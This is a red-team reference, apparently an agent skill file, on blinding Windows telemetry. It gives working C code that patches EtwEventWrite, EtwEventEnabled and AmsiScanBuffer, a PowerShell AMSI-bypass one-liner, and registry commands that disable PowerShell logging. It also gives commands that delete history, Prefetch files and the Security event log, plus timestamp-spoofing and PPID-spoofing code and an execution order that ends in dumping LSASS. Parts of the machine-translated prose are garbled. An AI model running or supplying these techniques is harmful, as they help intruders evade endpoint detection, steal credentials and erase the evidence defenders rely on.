# Telemetry Blindness: ETW / AMSI / Anti-Forensics

> Authorized Red Team / Adversary Simulation / Proprietary Product Testing Only. Prohibited for Unauthorized Targets.

EDR detection capabilities rely heavily on two telemetry pipelines: ETW (Event Tracing for Windows) and AMSI (Antimalware Scan Interface). This document summarizes red team countermeasures targeting these pipelines, supplemented by anti-forensics combinations such as Sysmon / PowerShell logging / timestamp spoofing.

Referenced MITRE ATT&CK techniques: T1562.001 / T1562.002 / T1562.006 / T1070 / T1027.

## 1. ETW Internal Structure

ETW is a high-performance event tracing framework built into Windows, used by EDR for "lightweight kernel telemetry." The providers most relevant to red teams are:

| Provider GUID | Name | Usage |
|--------------|------|-------|
| `{F4E1897C-BB5D-5668-F1D8-040F4D8DD344}` | Microsoft-Windows-Threat-Intelligence (ETW-TI) | Defender, MDE, Third-party EDR |
| `{A0C1853B-5C40-4B15-8766-3CF1C58F985A}` | Microsoft-Antimalware-Scan-Interface | Defender AMSI reporting |
| `{22FB2CD6-0E7B-422B-A0C7-2FAD1FD0E716}` | Microsoft-Windows-Kernel-Process | Process / Thread base events |
| `{2839FF94-8F12-4E1B-82E3-AF7AF77A450F}` | Microsoft-Windows-DotNETRuntime | .NET loading, JIT |
| `{E13C0D23-CCBC-4E12-931B-D9CC2EEE27E4}` | .NET CLR | CLR startup |

### Key User-mode APIs

| API | DLL | Function |
|-----|-----|----------|
| `EtwEventWrite` | `ntdll.dll` | Write event (most common) |
| `EtwEventWriteFull` | `ntdll.dll` | Event with activity ID |
| `EtwEventWriteEx` | `ntdll.dll` | Extended version |
| `NtTraceEvent` | `ntdll.dll` | Underlying implementation of EtwEventWrite |
| `NtTraceControl` | `ntdll.dll` | Control trace session (start/stop/query provider) |
| `EtwEventEnabled` | `ntdll.dll` | Check if provider is enabled |
| `EtwEventRegister` | `ntdll.dll` | Register provider |

### Call Chain
```text
Apply Code EventWrite(...)
  → Microsoft Envelope (TraceLogging API)
  → ntdll!EtwEventWrite[Full|Ex]
  → ntdll!NtTraceEvent (syscall)
  → nt!NtTraceEvent (kernel)
  → kernel ETW core → Consumer（EDR User-Purpose Subscription session）
```
## 2. ETW Patch: Three Methods

### Method A: EtwEventWrite Head Patch

Directly modify the `ntdll!EtwEventWrite` entry point to return success immediately:
```text
Original：
  4C 8B DC                 mov r11, rsp
  48 81 EC 88 00 00 00     sub rsp, 88h
  ...

patch Back（x64）：
  33 C0                    xor eax, eax       ; STATUS_SUCCESS = 0
  C3                       ret
```
C Code:
```c
#include <windows.h>

BOOL PatchEtwEventWrite(void) {
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (!hNtdll) return FALSE;

    FARPROC pEtw = GetProcAddress(hNtdll, "EtwEventWrite");
    if (!pEtw) return FALSE;

    BYTE patch[] = { 0x33, 0xC0, 0xC3 };   // xor eax,eax; ret
    DWORD oldProt = 0;

    // Attention.：VirtualProtect I could be myself. hook -> Use it. indirect syscall Version
    if (!VirtualProtect(pEtw, sizeof(patch), PAGE_EXECUTE_READWRITE, &oldProt))
        return FALSE;

    memcpy(pEtw, patch, sizeof(patch));

    VirtualProtect(pEtw, sizeof(patch), oldProt, &oldProt);
    return TRUE;
}
```
**OPSEC Warning**: Writing to ntdll memory itself is a source of ETW-TI monitoring events (`ALPC_MODIFY_PROCESS` / `PROTECTVM`).  
You must **first use an indirect syscall + bypass the NtProtectVirtualMemory hook before patching**,  
otherwise the patch hasn't taken effect when EDR already receives an alert.

### Method B: EtwEventEnabled always-false  

More stealthy: Do not modify `EtwEventWrite`; instead, make `EtwEventEnabled` always return FALSE.  
The application layer will then judge "provider is disabled" → skip calling `EtwEventWrite`, which is more friendly to memory hash integrity checks (many EDRs verify `EtwEventWrite` bytes).
```c
// EtwEventEnabled Usually return BOOLEAN (1 byte)
BYTE patch[] = { 0x32, 0xC0, 0xC3 };   // xor al,al; ret
```
### Method C: NtTraceControl to disable the provider

Use a syscall to directly close the EDR session (invasive, but does not modify ntdll bytes):
```c
// NtTraceControl(EtwpStopTrace, ...)
// Yes. SeSystemProfilePrivilege Or higher
// Applicable to Local Admin + UAC bypass Back
```
In practice, this approach is rarely used because:

- Closing the session itself triggers an "ETW provider stopped" event that is perceived by another pipeline.
- It requires high privileges.

### Method D: Kernel-mode ETW patch (only when BYOVD/kernel read/write already exists)
```text
nt!EtwpEventTracingProviderEnableInfo
nt!EtwThreatIntProvRegHandle
Direct 0 Let all ETW-TI Incident was abandoned
```
This BYOVD phase belongs to the attack-chain and is not covered in depth by this skill.

## 3. AMSI Bypass

AMSI is an interface provided by Windows for PowerShell / .NET / WMI / VBA to perform antivirus scanning before executing scripts.  
Red teams most frequently encounter PowerShell + AMSI.

### Classic AmsiScanBuffer Patch
```c
// amsi.dll!AmsiScanBuffer Entering：
//   mov eax, 0x80070057     ; E_INVALIDARG
//   ret 4                    ; (32bit) or ret (64bit)

BOOL PatchAmsi(void) {
    HMODULE h = LoadLibraryA("amsi.dll");
    if (!h) return FALSE;
    FARPROC p = GetProcAddress(h, "AmsiScanBuffer");
    if (!p) return FALSE;

    BYTE patch64[] = {
        0xB8, 0x57, 0x00, 0x07, 0x80,   // mov eax, 0x80070057
        0xC3                              // ret
    };
    DWORD old = 0;
    VirtualProtect(p, sizeof(patch64), PAGE_EXECUTE_READWRITE, &old);
    memcpy(p, patch64, sizeof(patch64));
    VirtualProtect(p, sizeof(patch64), old, &old);
    return TRUE;
}
```
PowerShell one-liner version (for reference in detection evasion only; itself signed/intercepted by Defender):
```powershell
# Concept Presentation——Real environment has to be confused. / HWBP
[Ref].Assembly.GetType('System.Management.Automation.'+$([char]65+'msi'+'Utils')).GetField($([char]97+'msiInitFailed'),'NonPublic,Static').SetValue($null,$true)
```
### Advanced Solution 1: Hardware Breakpoint AMSI Bypass

Do not modify the memory of `amsi.dll` (avoids triggering integrity scans):

1. Register a `AddVectoredExceptionHandler`.
2. Set a hardware breakpoint on `DR0` at the entry point of `AmsiScanBuffer`.
3. When the VEH is hit, set `RAX = 0x80070057`, `RIP` to the address of the `ret` instruction, and set `RSP += 8`.
4. Call `ContinueExecution`.

This shares the same infrastructure as the HWBP Blindside in `unhook-techniques.md` and can reuse the VEH.

### Advanced Solution 2: Corrupt AmsiContext / AmsiSession

Construct a malformed `AmsiContext` structure so that `AmsiScanBuffer` returns success prematurely due to an internal validation failure.
```text
// AmsiContext The head should be... "AMSI" Magical number
// Replace with "XXXX" → AmsiScanBuffer Internal verification failed but returned S_OK + AMSI_RESULT_CLEAN
```
### Advanced Solution 3: Reflectively Loading a Clean Copy of `amsi.dll`

Instead of using the system `amsi.dll`, reflectively load a clean copy into your own process and redirect the PowerShell engine's calls to AMSI.  
This is suitable for advanced EDR solutions that have already intercepted the `PowerShell.exe` launch during the loading phase.

## 4. Anti-Forensics: Clearing Artifacts

### Disable PowerShell ScriptBlock Logging
```powershell
# Registration form (needs administrator)）
Set-ItemProperty -Path 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging' `
    -Name 'EnableScriptBlockLogging' -Value 0 -Force

Set-ItemProperty -Path 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ModuleLogging' `
    -Name 'EnableModuleLogging' -Value 0 -Force

Set-ItemProperty -Path 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\Transcription' `
    -Name 'EnableTranscripting' -Value 0 -Force

# Group Policy Path：
# Computer Configuration → Administrative Templates → Windows Components →
#   Windows PowerShell → Turn on PowerShell Script Block Logging = Disabled
```
### Clear PowerShell history
```powershell
# Current Session
Clear-History
# Enduring history (PSReadLine)
Remove-Item (Get-PSReadLineOption).HistorySavePath -Force -ErrorAction SilentlyContinue
```
### Clear Prefetch
```powershell
# Yes. SYSTEM
Remove-Item 'C:\Windows\Prefetch\implant*.pf' -Force
# Full emptiness (movement, caution)）
# Remove-Item 'C:\Windows\Prefetch\*.pf' -Force
```
### Clear ETL logs
```powershell
# Stop. session After Delete etl
logman stop "EventLog-Security" -ets
Remove-Item 'C:\Windows\System32\winevt\Logs\Security.evtx' -Force -ErrorAction SilentlyContinue
# Note: Delete it directly .evtx I'm gonna get it. Event Log Service Recreate and Write "log cleared" Events (Event ID 1102)
# More hidden: RAM patch wevtsvc.dll It's... EventLog API（belong T1070.001）
```
### Timestamp Spoofing (T1070.006)
```powershell
$f = 'C:\Windows\Temp\implant.dll'
$ref = 'C:\Windows\System32\notepad.exe'
(Get-Item $f).CreationTime   = (Get-Item $ref).CreationTime
(Get-Item $f).LastWriteTime  = (Get-Item $ref).LastWriteTime
(Get-Item $f).LastAccessTime = (Get-Item $ref).LastAccessTime
```
## 5. Sysmon Evasion

Sysmon is the most common free telemetry solution in the community (many enterprises use olaf for configuration).

Key Events:

| Event ID | Meaning |
|----------|---------|
| 1 | ProcessCreate (includes PPID, CommandLine, Hash) |
| 7 | ImageLoad (DLL loading) |
| 8 | CreateRemoteThread |
| 10 | ProcessAccess (OpenProcess) |
| 11 | FileCreate |
| 12/13/14 | Registry |
| 22 | DNS Query |
| 25 | ProcessTampering (image hollowing) |

### Evasion Strategy

1. **Do not create new processes** — Perform all actions within an already injected process to bypass Event ID 1.
2. **PPID Spoofing** — Use `UpdateProcThreadAttribute(PROC_THREAD_ATTRIBUTE_PARENT_PROCESS)` to set the PPID to `explorer.exe`, making Sysmon's ProcessCreate event appear legitimate.
```c
STARTUPINFOEX si = {0};
PROCESS_INFORMATION pi = {0};
SIZE_T size = 0;
HANDLE hParent = OpenProcess(PROCESS_CREATE_PROCESS, FALSE, g_explorerPid);

si.StartupInfo.cb = sizeof(STARTUPINFOEX);
InitializeProcThreadAttributeList(NULL, 1, 0, &size);
si.lpAttributeList = (LPPROC_THREAD_ATTRIBUTE_LIST)HeapAlloc(GetProcessHeap(), 0, size);
InitializeProcThreadAttributeList(si.lpAttributeList, 1, 0, &size);
UpdateProcThreadAttribute(si.lpAttributeList, 0,
    PROC_THREAD_ATTRIBUTE_PARENT_PROCESS, &hParent, sizeof(HANDLE), NULL, NULL);

CreateProcessW(L"C:\\Windows\\System32\\notepad.exe", NULL, NULL, NULL, FALSE,
    EXTENDED_STARTUPINFO_PRESENT, NULL, NULL, &si.StartupInfo, &pi);
```
3. **Unbacked memory + Immutable Mirrors** — Process Hollowing is now captured in the new Sysmon via Event ID 25.  
   Prefer newer techniques like **module stomping** (overwriting a section of a legitimately loaded DLL) or **dirty vanity**, combined with PPID spoofing.

4. **No Remote Threads** — Avoid Event ID 8; use `NtCreateThreadEx` to execute / APCs / Early Bird APCs within your own process.

5. **DNS via DoH / HTTPS** — Avoid Event ID 22.

## 6. Call Stack Spoofing + Timestamps to Make Events Look Legitimate

Even if `ProcessCreate` cannot be avoided (e.g., in scenarios where spawning a child is mandatory), you can:

- Format the `CommandLine` to resemble that of legitimate software.
- Spoof the PPID to `services.exe` (mimicking a service started by the SCM).
- Modify the Image hash seen by `ImageLoad`: use **module stomping** to place implant code into the memory space of a signed DLL.
- Combine with CallStackSpoofer: even if Sysmon has `EnableCallTracing` enabled, it will not see the implant frames.

## 7. Practical OPSEC: Execution Order

**The wrong order causes EDR to generate alerts first**, resulting in subsequent actions being immediately blocked.

Correct order:
```text
1. AMSI bypass (HWBP First priority, avoid writing. amsi.dll)
   ─── Jean. .NET / PowerShell Load implant It's not being cleaned.
2. ETW patch (First patch EtwEventWrite，Anything else. syscall)
   ─── Turn off the telemetry of your own follow-up.
3. NtProtectVirtualMemory Use it. indirect syscall Call
   ─── Get ready."Clear."Memory Permission Switch Channel
4. Unhook ntdll (Peruns Fart) or enable indirect syscall
   ─── Erase user-style hook
5. Call stack spoof setup
   ─── When you're ready, all of it. syscall The Hypocrites
6. Actual payload Implementation (Injection / Horizontal / dump LSASS)
7. Clear the tracks. (PowerShell history / Prefetch / Timetamp)
```
Example of incorrect order:
```text
❌ First unhook ntdll → ETW-TI Report to the press immediately. PROTECTVM + module modification → SOC We've been informed.
❌ First dump LSASS → AMSI / ETW It's not pressed yet. → I'm sure of it. T1003.001 Call the police.
✅ AMSI → ETW → unhook → spoof → payload
```
## References

- ETW Threat Intelligence Provider: <https://learn.microsoft.com/en-us/windows/win32/etw/event-tracing-portal>
- ETW Patching Overview: <https://www.mdsec.co.uk/2020/03/hiding-your-net-etw/>
- AMSI Bypass Collection: <https://github.com/S3cur3Th1sSh1t/Amsi-Bypass-Powershell>
- Sysmon olaf Configuration: <https://github.com/olafhartong/sysmon-modular>
- PPID Spoofing: <https://blog.didierstevens.com/2017/03/20/>
- Ekko sleep mask: <https://github.com/Cracked5pider/Ekko>
- Foliage sleep obfuscation: <https://github.com/SecIdiot/FOLIAGE>
- MITRE T1562.002 (Disable Windows Event Logging): <https://attack.mitre.org/techniques/T1562/002/>
- MITRE T1562.006 (Indicator Blocking): <https://attack.mitre.org/techniques/T1562/006/>
- MITRE T1070 (Indicator Removal): <https://attack.mitre.org/techniques/T1070/>

## Route Callbacks

After completing this trio of steps (hook research → unhook → telemetry blinding), return to `SKILL.md` Step 5 to verify in the sandbox, then proceed to the next phase by following the initial access and lateral movement sections under `attack-chain/`.
